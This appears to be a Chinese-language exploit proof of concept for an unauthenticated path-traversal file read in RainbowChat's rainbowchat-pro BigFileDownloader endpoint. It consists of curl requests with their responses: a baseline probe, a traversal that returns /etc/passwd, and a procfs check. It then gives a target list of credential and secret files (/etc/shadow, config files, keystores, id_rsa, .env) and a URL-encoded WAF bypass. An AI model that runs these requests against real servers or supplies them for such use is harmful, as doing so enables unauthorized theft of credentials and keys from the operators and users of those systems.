# RainbowChat /rainbowchat-pro/BigFileDownloader 任意文件读取（未授权）
#
# 前置：目标部署 RainbowChat（rainbowchat-pro），文件基目录 /data/chatx/file/normal/
#       无需账号 / Cookie / Token / 签名

# 0) 基线：确认参数被直接拼接（拿一个真实 md5 打，看 500 报错里回显的完整路径）
curl -s -k "https://TARGET/rainbowchat-pro/BigFileDownloader?user_uid=400257&file_name=10000_8fb9c56c35d426a40856d608785508f0.mp4&file_md5=8fb9c56c35d426a40856d608785508f0&skip_length=0"
# -> HTTP 500 text/plain
#    要下载的文件/data/chatx/file/normal/8fb9c56c35d426a40856d608785508f0不存在于服务端磁盘上！
#    (user_uid=400257,file_name=...,file_md5=...,skipLength=0)

# 1) 穿越读取（HTTP 200 + 原始文件内容，../ 未被规范化）
curl -s -k "https://TARGET/rainbowchat-pro/BigFileDownloader?user_uid=400257&file_name=t.mp4&file_md5=../../../../etc/passwd&skip_length=0"
# -> HTTP 200 text/plain 888B
#    root:x:0:0:root:/root:/bin/bash
#    daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
#    ...
#    www-data:x:33:33:...
#    ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash

# 2) 对照：procfs 文件 length==0，会被长度校验拦下（不代表穿越失败）
curl -s -k "https://TARGET/rainbowchat-pro/BigFileDownloader?user_uid=400257&file_name=t.mp4&file_md5=../../../../proc/self/environ&skip_length=0"
# -> HTTP 500
#    要下载的文件/data/chatx/file/normal/../../../../proc/self/environ已损坏（文件长度为0）
#    注意：回显中 ../ 原样保留，说明路径未规范化

# 3) 常规挖掘顺序（Linux 部署）
#    /etc/passwd、/etc/shadow（若进程为 root）
#    应用配置：/data/chatx/conf/*、/home/ubuntu/**/application*.properties、*.yml
#    密钥：*.jks、*.p12、id_rsa、.env、带 password/token/secret 的配置文件
#    读深层路径时按基目录深度补足 ../（/data/chatx/file/normal/ -> 4 级到 /）

# 4) WAF 绕过尝试
curl -s -k "https://TARGET/rainbowchat-pro/BigFileDownloader?user_uid=1&file_name=t.mp4&file_md5=..%2f..%2f..%2f..%2fetc%2fpasswd&skip_length=0"